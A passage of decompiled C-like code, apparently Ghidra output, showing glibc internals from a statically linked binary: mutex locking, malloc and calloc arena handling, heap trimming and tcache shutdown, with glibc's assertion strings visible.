    iVar12 = local_68c;
  }
  goto switchD_00423364_default;
code_r0x00422485:
  iVar12 = local_68c;
  if ((int)uVar15 != 0) {
    if ((uint)local_650 == -1) {
      lVar40 = local_680[0xd];
      iVar13 = local_6a4;
LAB_00427076:
      do {
        *(int *)(in_FS_OFFSET + -0x18) = iVar13;
        iVar12 = local_68c;
      } while ((*(byte *)(lVar40 + -1) & 0x20) != 0);
    }
    else {
      do {
        while (ppppppuVar17 = pppppppuVar30[1], pppppppuVar30[2] <= ppppppuVar17) {
          *(undefined8 *)(puVar34 + -8) = 0x4224e5;
          uVar15 = FUN_00430d40(pppppppuVar30);
          if ((int)uVar15 == -1) {
            lVar40 = local_680[0xd];
            iVar12 = local_68c;
            if ((*(byte *)(lVar40 + -1) & 0x20) == 0) goto switchD_00423364_default;
            iVar13 = *(int *)(in_FS_OFFSET + -0x18);
            goto LAB_00427076;
          }
          if ((*(byte *)(plVar21[0xd] + 1 + (long)(int)uVar15 * 2) & 0x20) == 0) goto LAB_004224fd;
        }
        pppppppuVar30[1] = (uint ******)((long)ppppppuVar17 + 1);
        uVar15 = (ulong)*(byte *)ppppppuVar17;
      } while ((*(byte *)(plVar21[0xd] + 1 + uVar15 * 2) & 0x20) != 0);
LAB_004224fd:
      *(undefined8 *)(puVar34 + -8) = 0x42250c;
      FUN_00431cd0(local_698,uVar15 & 0xff);
      iVar12 = local_68c;
    }
  }
switchD_00423364_default:
  local_68c = iVar12;
  local_650 = (uint *******)CONCAT44(local_650._4_4_,*(uint *)local_698);
  if ((*(uint *)local_698 & 0x8000) == 0) {
    ppppppuVar17 = local_698[0x11];
    iVar12 = *(int *)((long)ppppppuVar17 + 4);
    if (DAT_005503e0 == '\0') {
      if (iVar12 != 0) goto LAB_00422a59;
      ppppppuVar17[1] = (uint *****)0x0;
      LOCK();
      iVar12 = *(int *)local_698[0x11];
      *(int *)local_698[0x11] = 0;
      UNLOCK();
      if (1 < iVar12) {
        *(undefined8 *)(puVar34 + -8) = 0x422c39;
        FUN_00433b40();
      }
    }
    else if (iVar12 == 0) {
      ppppppuVar17[1] = (uint *****)0x0;
      *(undefined4 *)local_698[0x11] = 0;
    }
    else {
LAB_00422a59:
      *(int *)((long)ppppppuVar17 + 4) = iVar12 + -1;
    }
  }
  *(undefined8 *)(puVar34 + -8) = 0x422a67;
  FUN_004339f0(ppcVar43);
  if (local_468 != pppppppuVar41) {
    *(undefined8 *)(puVar34 + -8) = 0x422a78;
    FUN_0043c9f0();
  }
  plVar21 = local_6a0;
  puVar27 = puVar34;
  if (local_68c == -1) {
    local_68c = 0xffffffff;
    for (puVar22 = local_700; puVar22 != (ulong *)0x0; puVar22 = (ulong *)puVar22[1]) {
      uVar15 = 0;
      if (*puVar22 != 0) {
        do {
          uVar16 = *(undefined8 *)puVar22[uVar15 + 2];
          *(undefined8 *)(puVar34 + -8) = 0x4232dd;
          FUN_0043c9f0(uVar16);
          lVar40 = uVar15 + 2;
          uVar15 = uVar15 + 1;
          *(undefined8 *)puVar22[lVar40] = 0;
        } while (uVar15 < *puVar22);
      }
    }
LAB_00422649:
    local_68c = -1;
  }
  else if (local_6a0 != (long *)0x0) {
    lVar40 = *local_6a0;
    *(undefined8 *)(puVar34 + -8) = 0x423376;
    FUN_0043c9f0(lVar40);
    *plVar21 = 0;
  }
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return local_68c;
  }
  *(undefined8 *)(puVar27 + -8) = 0x42aa69;
  FUN_0045c240();
}

// ---- FUN_0042c250 @ 0042c250 ----

ulong FUN_0042c250(undefined8 param_1,ulong param_2,ulong param_3,long param_4)

{
  int iVar1;
  int *piVar2;
  long lVar3;
  ulong uVar4;
  long lVar5;
  long in_FS_OFFSET;
  
  lVar5 = param_2 * param_3;
  if (lVar5 == 0) {
    return 0;
  }
  if ((*(byte *)(param_4 + 1) & 0x80) == 0) {
    piVar2 = *(int **)(param_4 + 0x88);
    lVar3 = *(long *)(in_FS_OFFSET + 0x10);
    if ((DAT_005503e0 == '\0') || (*(long *)(piVar2 + 2) != 0)) {
      if (lVar3 == *(long *)(piVar2 + 2)) {
        piVar2[1] = piVar2[1] + 1;
      }
      else {
        LOCK();
        iVar1 = *piVar2;
        if (iVar1 == 0) {
          *piVar2 = 1;
        }
        UNLOCK();
        if (iVar1 != 0) {
                    /* try { // try from 0042c3d0 to 0042c3d4 has its CatchHandler @ 0042c3e2 */
          FUN_00433a80();
        }
        *(long *)(*(long *)(param_4 + 0x88) + 8) = lVar3;
      }
    }
    else {
      *piVar2 = 1;
      *(long *)(piVar2 + 2) = lVar3;
    }
  }
                    /* try { // try from 0042c2d6 to 0042c2da has its CatchHandler @ 0042c3e2 */
  uVar4 = FUN_00431350(param_4,param_1,lVar5);
  if ((*(byte *)(param_4 + 1) & 0x80) == 0) {
    lVar3 = *(long *)(param_4 + 0x88);
    iVar1 = *(int *)(lVar3 + 4);
    if (DAT_005503e0 == '\0') {
      if (iVar1 == 0) {
        *(undefined8 *)(lVar3 + 8) = 0;
        LOCK();
        iVar1 = **(int **)(param_4 + 0x88);
        **(int **)(param_4 + 0x88) = 0;
        UNLOCK();
        if (1 < iVar1) {
          FUN_00433b40();
        }
        goto joined_r0x0042c323;
      }
    }
    else if (iVar1 == 0) {
      *(undefined8 *)(lVar3 + 8) = 0;
      **(undefined4 **)(param_4 + 0x88) = 0;
      goto joined_r0x0042c323;
    }
    *(int *)(lVar3 + 4) = iVar1 + -1;
  }
joined_r0x0042c323:
  if (lVar5 - uVar4 != 0) {
    return uVar4 / param_2;
  }
  return param_3;
}

// ---- FUN_00431c20 @ 00431c20 ----

undefined8 FUN_00431c20(void)

{
  return 0;
}

// ---- FUN_00435c20 @ 00435c20 ----
undefined8 FUN_00435c20(uint *param_1)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined8 uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  long in_FS_OFFSET;
  bool bVar10;
  undefined4 local_44;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar2 = *(uint *)(in_FS_OFFSET + 0x2d0);
  uVar3 = param_1[4] & 0x7f;
  if (uVar3 < 0x34) {
    if (uVar3 < 0x30) {
      if (0x13 < uVar3) {
        if (3 < uVar3 - 0x20) goto LAB_00435f14;
        goto LAB_00435e29;
      }
      if ((param_1[4] & 0x70) == 0) {
LAB_00435f14:
        uVar6 = 0x16;
        goto LAB_00435d12;
      }
      puVar1 = param_1 + 8;
      *(uint **)(in_FS_OFFSET + 0x2f0) = puVar1;
      uVar3 = *param_1;
      uVar5 = 0;
LAB_00435c8d:
      do {
        uVar8 = uVar3;
        if (uVar3 == 0) {
          LOCK();
          uVar8 = *param_1;
          if (uVar8 == 0) {
            *param_1 = uVar2 | uVar5;
            uVar8 = 0;
          }
          UNLOCK();
          if (uVar8 == 0) {
            if (param_1[2] != 0x7ffffffe) {
              param_1[1] = 1;
              *(uint **)((*(ulong *)(in_FS_OFFSET + 0x2e0) & 0xfffffffffffffffe) - 8) = puVar1;
              *(undefined8 *)(param_1 + 8) = *(undefined8 *)(in_FS_OFFSET + 0x2e0);
              *(long *)(param_1 + 6) = *(long *)(in_FS_OFFSET + 0x10) + 0x2e0;
              *(uint **)(in_FS_OFFSET + 0x2e0) = puVar1;
              *(undefined8 *)(in_FS_OFFSET + 0x2f0) = 0;
              goto LAB_00435d05;
            }
            param_1[1] = 0;
            LOCK();
            uVar2 = *param_1;
            *param_1 = 0;
            UNLOCK();
            if (1 < (int)uVar2) {
              FUN_00433b60(param_1,0x80);
            }
            goto LAB_00436157;
          }
        }
        if ((uVar8 & 0x40000000) == 0) {
          if ((uVar8 & 0x3fffffff) == uVar2) {
            if ((param_1[4] & 0x7f) == 0x12) goto LAB_004361a2;
            if ((param_1[4] & 0x7f) == 0x11) goto LAB_0043617e;
          }
          if (-1 < (int)uVar8) {
            LOCK();
            uVar3 = *param_1;
            bVar10 = uVar8 == uVar3;
            if (bVar10) {
              *param_1 = uVar8 | 0x80000000;
              uVar3 = uVar8;
            }
            UNLOCK();
            if (!bVar10) goto LAB_00435c8d;
          }
          syscall();
          uVar3 = *param_1;
          uVar5 = 0x80000000;
          goto LAB_00435c8d;
        }
        LOCK();
        uVar3 = *param_1;
        bVar10 = uVar8 == uVar3;
        if (bVar10) {
          *param_1 = uVar8 & 0x80000000 | uVar2 | uVar5;
          uVar3 = uVar8;
        }
        UNLOCK();
      } while (!bVar10);
      param_1[1] = 1;
      param_1[2] = 0x7fffffff;
      *(uint **)((*(ulong *)(in_FS_OFFSET + 0x2e0) & 0xfffffffffffffffe) - 8) = puVar1;
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(in_FS_OFFSET + 0x2e0);
      *(long *)(param_1 + 6) = *(long *)(in_FS_OFFSET + 0x10) + 0x2e0;
      *(uint **)(in_FS_OFFSET + 0x2e0) = puVar1;
LAB_00435eea:
      *(undefined8 *)(in_FS_OFFSET + 0x2f0) = 0;
      uVar6 = 0x82;
      goto LAB_00435d12;
    }
LAB_00435e29:
    uVar3 = param_1[4] & 3;
    if ((param_1[4] & 0x10) == 0) {
      if ((*param_1 & 0x3fffffff) == uVar2) {
        if (uVar3 == 2) goto LAB_004361a2;
        if (uVar3 == 1) goto LAB_0043617e;
      }
      LOCK();
      uVar5 = *param_1;
      if (uVar5 == 0) {
        *param_1 = uVar2;
        uVar5 = 0;
      }
      UNLOCK();
      if (uVar5 != 0) {
        uVar8 = param_1[4] & 0x80;
        uVar5 = FUN_0049f0a0(param_1,0,0,uVar8);
        if ((uVar5 & 0xffffffdf) == 3) {
          if (uVar5 != 0x23) goto LAB_004360d0;
          goto LAB_004360be;
        }
        if ((*param_1 & 0x40000000) != 0) {
          FUN_004200d0("robust || (oldval & FUTEX_OWNER_DIED) == 0","pthread_mutex_lock.c",0x1b4,
                       "__pthread_mutex_lock_full");
        }
      }
LAB_00435e13:
      param_1[1] = 1;
    }
    else {
      puVar1 = param_1 + 8;
      *(ulong *)(in_FS_OFFSET + 0x2f0) = (ulong)puVar1 | 1;
      if (uVar2 == (*param_1 & 0x3fffffff)) {
        if (uVar3 == 2) {
LAB_004361a2:
          *(undefined8 *)(in_FS_OFFSET + 0x2f0) = 0;
          goto LAB_004361af;
        }
        if (uVar3 == 1) {
LAB_0043617e:
          *(undefined8 *)(in_FS_OFFSET + 0x2f0) = 0;
          goto LAB_00435fa5;
        }
      }
      LOCK();
      uVar5 = *param_1;
      if (uVar5 == 0) {
        *param_1 = uVar2;
      }
      UNLOCK();
      if (uVar5 != 0) {
        uVar5 = FUN_0049f0a0(param_1,0,0,0x80);
        if ((uVar5 & 0xffffffdf) == 3) {
          if (uVar5 != 0x23) {
            FUN_004200d0("e != ESRCH || !robust","pthread_mutex_lock.c",0x1aa,
                         "__pthread_mutex_lock_full");
          }
          uVar8 = 0x80;
LAB_004360be:
          if (uVar3 - 1 < 2) {
            FUN_004200d0("e != EDEADLK || (kind != PTHREAD_MUTEX_ERRORCHECK_NP && kind != PTHREAD_MUTEX_RECURSIVE_NP)"
                         ,"pthread_mutex_lock.c",0x1a5,"__pthread_mutex_lock_full");
          }
LAB_004360d0:
          do {
            local_44 = 0;
            FUN_0049ef70(&local_44,0,0,0,uVar8);
          } while( true );
        }
        if ((*param_1 & 0x40000000) != 0) {
          LOCK();
          *param_1 = *param_1 & 0xbfffffff;
          UNLOCK();
          param_1[1] = 1;
          param_1[2] = 0x7fffffff;
          *(uint **)((*(ulong *)(in_FS_OFFSET + 0x2e0) & 0xfffffffffffffffe) - 8) = puVar1;
          *(undefined8 *)(param_1 + 8) = *(undefined8 *)(in_FS_OFFSET + 0x2e0);
          *(long *)(param_1 + 6) = *(long *)(in_FS_OFFSET + 0x10) + 0x2e0;
          *(ulong *)(in_FS_OFFSET + 0x2e0) = (ulong)puVar1 | 1;
          goto LAB_00435eea;
        }
      }
      if (param_1[2] == 0x7ffffffe) {
        param_1[1] = 0;
        syscall();
LAB_00436157:
        *(undefined8 *)(in_FS_OFFSET + 0x2f0) = 0;
        uVar6 = 0x83;
        goto LAB_00435d12;
      }
      param_1[1] = 1;
      *(uint **)((*(ulong *)(in_FS_OFFSET + 0x2e0) & 0xfffffffffffffffe) - 8) = puVar1;
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(in_FS_OFFSET + 0x2e0);
      *(long *)(param_1 + 6) = *(long *)(in_FS_OFFSET + 0x10) + 0x2e0;
      *(ulong *)(in_FS_OFFSET + 0x2e0) = (ulong)puVar1 | 1;
      *(undefined8 *)(in_FS_OFFSET + 0x2f0) = 0;
    }
LAB_00435d05:
    param_1[3] = param_1[3] + 1;
    param_1[2] = uVar2;
  }
  else {
    if (3 < uVar3 - 0x40) goto LAB_00435f14;
    uVar3 = *param_1;
    uVar5 = 0xffffffff;
    if (param_1[2] != uVar2) {
LAB_00435d60:
      while( true ) {
        uVar8 = uVar3 >> 0x13;
        iVar4 = FUN_00437bd0();
        if ((int)uVar8 < iVar4) break;
        uVar6 = FUN_004377b0(uVar5,uVar8);
        if ((int)uVar6 != 0) goto LAB_00435d12;
        uVar7 = uVar3 & 0xfff80000;
        uVar9 = uVar7 | 1;
        LOCK();
        uVar3 = *param_1;
        if (uVar7 == uVar3) {
          *param_1 = uVar9;
        }
        UNLOCK();
        if (uVar7 == uVar3) {
LAB_00435e08:
          if (param_1[2] != 0) {
            FUN_004200d0("mutex->__data.__owner == 0","pthread_mutex_lock.c",0x247,
                         "__pthread_mutex_lock_full");
          }
          goto LAB_00435e13;
        }
        while( true ) {
          LOCK();
          uVar3 = *param_1;
          if (uVar9 == uVar3) {
            *param_1 = uVar7 | 2;
            uVar3 = uVar9;
          }
          UNLOCK();
          uVar5 = uVar8;
          if ((uVar3 & 0xfff80000) != uVar7) break;
          if (uVar7 != uVar3) {
            syscall();
          }
          LOCK();
          uVar3 = *param_1;
          if (uVar7 == uVar3) {
            *param_1 = uVar7 | 2;
          }
          UNLOCK();
          if (uVar7 == uVar3) goto LAB_00435e08;
        }
      }
      if (uVar5 != 0xffffffff) {
        FUN_004377b0(uVar5,0xffffffff);
      }
      goto LAB_00435f14;
    }
    if ((param_1[4] & 3) == 2) {
LAB_004361af:
      uVar6 = 0x23;
      goto LAB_00435d12;
    }
    if ((param_1[4] & 3) != 1) goto LAB_00435d60;
LAB_00435fa5:
    if (param_1[1] == 0xffffffff) {
      uVar6 = 0xb;
      goto LAB_00435d12;
    }
    param_1[1] = param_1[1] + 1;
  }
  uVar6 = 0;
LAB_00435d12:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar6;
  }
  FUN_0045c240();
}

// ---- FUN_00438720 @ 00438720 ----

void FUN_00438720(undefined4 *param_1,ulong param_2)

{
  undefined8 *puVar1;
  uint uVar2;
  int iVar3;
  ulong uVar4;
  long lVar5;
  ulong uVar6;
  long *plVar7;
  long *plVar8;
  undefined8 *puVar9;
  ulong uVar10;
  long lVar11;
  long in_FS_OFFSET;
  char local_41;
  long local_40;
  
  uVar6 = DAT_0054fb08;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (0xffff < param_2) {
    if (param_1 == &DAT_0054fba0) {
      if (DAT_0054fb00 <= (*(ulong *)(DAT_0054fba8 + 8) & 0xfffffffffffffff8)) {
        if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
          FUN_00438530(DAT_0054fb08);
          return;
        }
        goto LAB_00438b35;
      }
    }
    else {
      plVar8 = *(long **)(param_1 + 2);
      puVar9 = (undefined8 *)((ulong)plVar8 & 0xfffffffffc000000);
      if ((undefined4 *)*puVar9 != param_1) {
        FUN_004200d0("heap->ar_ptr == av","malloc.c",0x11c2,"_int_free_maybe_trim");
      }
      if (plVar8 == puVar9 + 6) {
        do {
          puVar1 = (undefined8 *)puVar9[1];
          lVar11 = puVar1[2] + -0x10;
          uVar10 = (ulong)((int)puVar1 + (int)lVar11 & 0xf);
          plVar7 = (long *)((lVar11 - uVar10) + (long)puVar1);
          if (plVar7[1] != 1) {
            FUN_004200d0("chunksize_nomask (p) == (0 | PREV_INUSE)","arena.c",0x228,"heap_trim");
          }
          plVar7 = (long *)((long)plVar7 - *plVar7);
          lVar11 = (plVar7[1] & 0xfffffffffffffff8U) + uVar10;
          if (0x3e < lVar11 + 0xfU) {
            FUN_004200d0("new_size > 0 && new_size < (long) (2 * MINSIZE)","arena.c",0x22b,
                         "heap_trim");
          }
          uVar10 = lVar11 + 0x10;
          if (((plVar7[1] & 1U) == 0) && (uVar10 = uVar10 + *plVar7, 0x3fffffe < uVar10 - 1)) {
            FUN_004200d0("new_size > 0 && new_size < max_size","arena.c",0x22e,"heap_trim");
          }
          if ((0x4000000 - puVar1[2]) + uVar10 < uVar6 + 0x20 + puVar9[4]) {
            uVar10 = plVar8[1];
            break;
          }
          *(long *)(param_1 + 0x20c) = *(long *)(param_1 + 0x20c) - puVar9[2];
          if (DAT_00562eb8 == puVar9 + 0x800000) {
            DAT_00562eb8 = (undefined8 *)0x0;
          }
          FUN_0045af60(puVar9,0x4000000);
          if ((*(byte *)(plVar7 + 1) & 1) == 0) {
            plVar7 = (long *)((long)plVar7 - *plVar7);
            FUN_00438650(plVar7);
          }
          if (((long)plVar7 + uVar10 & puVar1[4] - 1) != 0) {
            FUN_004200d0("((unsigned long) ((char *) p + new_size) & (heap->pagesize - 1)) == 0",
                         "arena.c",0x23d,"heap_trim");
          }
          if ((long)plVar7 + uVar10 != puVar1[2] + (long)puVar1) {
            FUN_004200d0("((char *) p + new_size) == ((char *) heap + heap->size)","arena.c",0x23f,
                         "heap_trim");
          }
          uVar10 = uVar10 | 1;
          *(long **)(param_1 + 2) = plVar7;
          plVar7[1] = uVar10;
          plVar8 = plVar7;
          puVar9 = puVar1;
        } while (plVar7 == puVar1 + 6);
      }
      else {
        uVar10 = plVar8[1];
      }
      uVar2 = DAT_00550a58;
      uVar10 = uVar10 & 0xfffffffffffffff8;
      if ((((DAT_0054fb00 <= uVar10) && (uVar4 = uVar10 - 0x21, -1 < (long)uVar4)) &&
          (uVar6 < uVar4)) &&
         ((uVar6 = -puVar9[4] & uVar4 - uVar6, uVar6 != 0 &&
          (lVar11 = puVar9[2] - uVar6, 0x2f < lVar11)))) {
        if ((int)DAT_0054fae0 < 0) {
          DAT_0054fae0 = DAT_00550a58;
          if (DAT_00550a58 == 0) {
            iVar3 = FUN_0045a3e0("/proc/sys/vm/overcommit_memory",0x80000);
            if (-1 < iVar3) {
              lVar5 = FUN_0045a510(iVar3,&local_41,1);
              DAT_0054fae0 = uVar2;
              if (0 < lVar5) {
                DAT_0054fae0 = (uint)(local_41 == '2');
              }
              FUN_0045a210(iVar3);
            }
            if (DAT_0054fae0 == 0) goto LAB_0043896b;
          }
LAB_00438a14:
          lVar5 = FUN_0045ae70((long)puVar9 + lVar11,uVar6,0,0x32,0xffffffff,0);
          if (lVar5 == -1) goto LAB_004388d0;
          puVar9[3] = lVar11;
        }
        else {
          if (DAT_0054fae0 != 0) goto LAB_00438a14;
LAB_0043896b:
          FUN_0045ae10((long)puVar9 + lVar11,uVar6,4);
        }
        puVar9[2] = lVar11;
        *(ulong *)(param_1 + 0x20c) = *(long *)(param_1 + 0x20c) - uVar6;
        plVar8[1] = uVar10 - uVar6 | 1;
      }
    }
  }
LAB_004388d0:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
LAB_00438b35:
  FUN_0045c240();
}

// ---- FUN_0043b320 @ 0043b320 ----

long FUN_0043b320(undefined8 param_1)

{
  int iVar1;
  long lVar2;
  int *piVar3;
  int *piVar4;
  long in_FS_OFFSET;
  
  if (DAT_005503e0 == '\0') {
    piVar3 = *(int **)(in_FS_OFFSET + -0x30);
    if (piVar3 == (int *)0x0) {
      piVar3 = (int *)FUN_00439210(param_1,0);
      lVar2 = FUN_00439a00(piVar3,param_1);
      if (lVar2 != 0) goto LAB_0043b40a;
      if (piVar3 != (int *)0x0) goto code_r0x0043b3f1;
LAB_0043b413:
      if (lVar2 == 0) goto LAB_0043b41c;
    }
    else {
      LOCK();
      iVar1 = *piVar3;
      if (iVar1 == 0) {
        *piVar3 = 1;
      }
      UNLOCK();
      if (iVar1 != 0) {
        FUN_00433a80(piVar3);
      }
      lVar2 = FUN_00439a00(piVar3,param_1);
      if (lVar2 == 0) {
code_r0x0043b3f1:
        piVar3 = (int *)FUN_00439970(piVar3,param_1);
        lVar2 = FUN_00439a00(piVar3,param_1);
LAB_0043b40a:
        if (piVar3 != (int *)0x0) {
          LOCK();
          iVar1 = *piVar3;
          *piVar3 = 0;
          UNLOCK();
          if (1 < iVar1) {
            FUN_00433b40(piVar3);
          }
        }
        goto LAB_0043b413;
      }
      LOCK();
      iVar1 = *piVar3;
      *piVar3 = 0;
      UNLOCK();
      if (1 < iVar1) {
        FUN_00433b40(piVar3);
      }
    }
    if ((*(ulong *)(lVar2 + -8) & 2) == 0) {
      piVar4 = &DAT_0054fba0;
      if ((*(ulong *)(lVar2 + -8) & 4) != 0) {
        piVar4 = *(int **)(lVar2 - 0x10U & 0xfffffffffc000000);
      }
      if (piVar4 != piVar3) {
        FUN_004200d0("!victim || chunk_is_mmapped (mem2chunk (victim)) || ar_ptr == arena_for_chunk (mem2chunk (victim))"
                     ,"malloc.c",0xccc,"__libc_malloc2");
      }
    }
  }
  else {
    lVar2 = FUN_00439a00(&DAT_0054fba0,param_1);
    if (lVar2 != 0) {
      if ((*(ulong *)(lVar2 + -8) & 2) != 0) {
        return lVar2;
      }
      if ((*(ulong *)(lVar2 + -8) & 4) == 0) {
        return lVar2;
      }
      if (*(undefined4 **)(lVar2 - 0x10U & 0xfffffffffc000000) == &DAT_0054fba0) {
        return lVar2;
      }
      FUN_004200d0("!victim || chunk_is_mmapped (mem2chunk (victim)) || &main_arena == arena_for_chunk (mem2chunk (victim))"
                   ,"malloc.c",0xcb6,"__libc_malloc2");
    }
LAB_0043b41c:
    lVar2 = 0;
  }
  return lVar2;
}

// ---- FUN_0043ba50 @ 0043ba50 ----

undefined1 (*) [16] FUN_0043ba50(ulong param_1)

{
  int iVar1;
  undefined1 (*pauVar2) [16];
  ulong uVar3;
  int *piVar4;
  undefined1 (*pauVar5) [16];
  ulong uVar6;
  undefined1 (*pauVar7) [16];
  uint uVar8;
  undefined1 (*pauVar9) [16];
  long in_FS_OFFSET;
  bool bVar10;
  
  if (DAT_005503e0 == '\0') {
    pauVar5 = *(undefined1 (**) [16])(in_FS_OFFSET + -0x30);
    if (pauVar5 == (undefined1 (*) [16])0x0) {
      pauVar2 = (undefined1 (*) [16])FUN_00439210(param_1,0);
      pauVar9 = pauVar2;
      uVar3 = 0;
      if (pauVar2 == (undefined1 (*) [16])0x0) goto LAB_0043ba85;
    }
    else {
      LOCK();
      bVar10 = *(int *)*pauVar5 == 0;
      if (bVar10) {
        *(undefined4 *)*pauVar5 = 1;
      }
      UNLOCK();
      pauVar2 = pauVar5;
      if (!bVar10) {
        FUN_00433a80(pauVar5);
      }
    }
    pauVar9 = *(undefined1 (**) [16])((long)*pauVar2 + 8);
    uVar3 = *(ulong *)((long)*pauVar9 + 8) & 0xfffffffffffffff8;
    pauVar5 = pauVar2;
    if ((pauVar2 != (undefined1 (*) [16])&DAT_0054fba0) &&
       (uVar6 = (((ulong)pauVar9 & 0xfffffffffc000000) +
                *(long *)(((ulong)pauVar9 & 0xfffffffffc000000) + 0x18)) - (long)pauVar9,
       uVar3 < uVar6)) {
      uVar3 = uVar6;
    }
  }
  else {
    pauVar5 = (undefined1 (*) [16])&DAT_0054fba0;
    pauVar9 = DAT_0054fba8;
    uVar3 = *(ulong *)((long)*DAT_0054fba8 + 8) & 0xfffffffffffffff8;
  }
LAB_0043ba85:
  pauVar2 = (undefined1 (*) [16])FUN_00439a00(pauVar5,param_1);
  if (pauVar2 == (undefined1 (*) [16])0x0) {
    if (DAT_005503e0 != '\0') {
      return (undefined1 (*) [16])0x0;
    }
    if (pauVar5 == (undefined1 (*) [16])0x0) {
      return (undefined1 (*) [16])0x0;
    }
    piVar4 = (int *)FUN_00439970(pauVar5,param_1);
    pauVar2 = (undefined1 (*) [16])FUN_00439a00(piVar4,param_1);
    if (piVar4 != (int *)0x0) {
      LOCK();
      iVar1 = *piVar4;
      *piVar4 = 0;
      UNLOCK();
      if (1 < iVar1) {
        FUN_00433b40(piVar4);
      }
    }
    if (pauVar2 == (undefined1 (*) [16])0x0) {
      return (undefined1 (*) [16])0x0;
    }
LAB_0043bc6e:
    uVar6 = *(ulong *)(pauVar2[-1] + 8);
    uVar8 = (uint)uVar6;
LAB_0043badf:
    pauVar7 = pauVar2 + -1;
    if ((uVar8 & 2) != 0) {
LAB_0043bc10:
      if (DAT_00562ed4 == 0) {
        return pauVar2;
      }
      goto LAB_0043bcd3;
    }
  }
  else {
    uVar6 = *(ulong *)(pauVar2[-1] + 8);
    if ((uVar6 & 2) != 0) {
      if ((DAT_005503e0 == '\0') && (pauVar5 != (undefined1 (*) [16])0x0)) {
LAB_0043bac2:
        LOCK();
        iVar1 = *(int *)*pauVar5;
        *(undefined4 *)*pauVar5 = 0;
        UNLOCK();
        if (1 < iVar1) {
LAB_0043bd30:
          FUN_00433b40(pauVar5);
          goto LAB_0043bc6e;
        }
        uVar6 = *(ulong *)(pauVar2[-1] + 8);
        uVar8 = (uint)uVar6;
        goto LAB_0043badf;
      }
      goto LAB_0043bc10;
    }
    pauVar7 = pauVar2 + -1;
    if ((uVar6 & 4) == 0) {
      if (pauVar5 != (undefined1 (*) [16])&DAT_0054fba0) goto LAB_0043bd45;
      if (DAT_005503e0 == '\0') goto LAB_0043bac2;
    }
    else {
      if (pauVar5 != *(undefined1 (**) [16])((ulong)pauVar7 & 0xfffffffffc000000)) {
LAB_0043bd45:
        FUN_004200d0("!mem || chunk_is_mmapped (mem2chunk (mem)) || av == arena_for_chunk (mem2chunk (mem))"
                     ,"malloc.c",0xe66,"__libc_calloc2");
      }
      if ((DAT_005503e0 == '\0') && (pauVar5 != (undefined1 (*) [16])0x0)) {
        LOCK();
        iVar1 = *(int *)*pauVar5;
        *(uint *)*pauVar5 = (uint)uVar6 & 2;
        UNLOCK();
        if (iVar1 < 2) goto LAB_0043bc6e;
        goto LAB_0043bd30;
      }
    }
  }
  uVar6 = uVar6 & 0xfffffffffffffff8;
  param_1 = uVar6;
  if (DAT_00562ed4 == 0) {
    if (uVar3 <= uVar6) {
      param_1 = uVar3;
    }
    if (pauVar9 != pauVar7) {
      param_1 = uVar6;
    }
  }
  param_1 = param_1 - 8;
  uVar3 = param_1 >> 3;
  if (param_1 < 0x50) {
    *(undefined8 *)pauVar2[1] = 0;
    *pauVar2 = (undefined1  [16])0x0;
    *(undefined1 (*) [16])(pauVar2[-1] + uVar3 * 8) = (undefined1  [16])0x0;
    if (uVar3 < 6) {
      return pauVar2;
    }
    *(undefined1 (*) [16])(pauVar2[1] + 8) = (undefined1  [16])0x0;
    *(undefined1 (*) [16])(pauVar2[-2] + uVar3 * 8) = (undefined1  [16])0x0;
    return pauVar2;
  }
LAB_0043bcd3:
  pauVar5 = (undefined1 (*) [16])thunk_FUN_0043e8d0(pauVar2,0,param_1);
  return pauVar5;
}

// ---- FUN_0043c200 @ 0043c200 ----

void FUN_0043c200(void)

{
  ulong *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined *puVar4;
  ulong *puVar5;
  ulong uVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  int *piVar10;
  undefined4 *puVar11;
  ulong *puVar12;
  long in_FS_OFFSET;
  bool bVar13;
  
  puVar4 = *(undefined **)(in_FS_OFFSET + -0x70);
  *(undefined **)(in_FS_OFFSET + -0x70) = &DAT_00521728;
  if ((puVar4 != &DAT_00521728) && (puVar4 != &DAT_00521720)) {
    puVar12 = (ulong *)(puVar4 + 0x98);
    do {
      while (puVar5 = (ulong *)*puVar12, puVar5 != (ulong *)0x0) {
        if (((ulong)puVar5 & 0xf) != 0) {
          FUN_00437e50("tcache_thread_shutdown(): unaligned tcache chunk detected");
        }
        puVar1 = puVar5 + -2;
        piVar10 = &DAT_0054fba0;
        *puVar12 = (ulong)puVar5 >> 0xc ^ *puVar5;
        puVar5[1] = 0;
        uVar6 = puVar5[-1];
        uVar9 = uVar6 & 0xfffffffffffffff8;
        if ((uVar6 & 4) != 0) {
          piVar10 = *(int **)((ulong)puVar1 & 0xfffffffffc000000);
        }
        uVar3 = *(undefined4 *)(in_FS_OFFSET + -0x18);
        if ((uVar6 & 2) == 0) {
          if (DAT_005503e0 == '\0') {
            LOCK();
            iVar2 = *piVar10;
            if (iVar2 == 0) {
              *piVar10 = 1;
            }
            UNLOCK();
            if (iVar2 == 0) {
              FUN_00438ca0();
            }
            else {
              FUN_00433a80();
              FUN_00438ca0(piVar10,puVar1,uVar9);
            }
            LOCK();
            iVar2 = *piVar10;
            *piVar10 = 0;
            UNLOCK();
            if (1 < iVar2) {
              FUN_00433b40();
            }
          }
          else {
            FUN_00438ca0();
          }
        }
        else {
          if (((DAT_0054fb50 == 0) && (DAT_0054fb10 < uVar6)) && (uVar6 < 0x2000001)) {
            DAT_0054fb00 = uVar9 * 2;
            DAT_0054fb10 = uVar9;
          }
          FUN_00437f50(puVar1);
        }
        *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar3;
      }
      puVar12 = puVar12 + 1;
    } while ((ulong *)(puVar4 + 0x2f8) != puVar12);
    puVar11 = &DAT_0054fba0;
    if ((*(ulong *)(puVar4 + -8) & 4) != 0) {
      puVar11 = *(undefined4 **)((ulong)(puVar4 + -0x10) & 0xfffffffffc000000);
    }
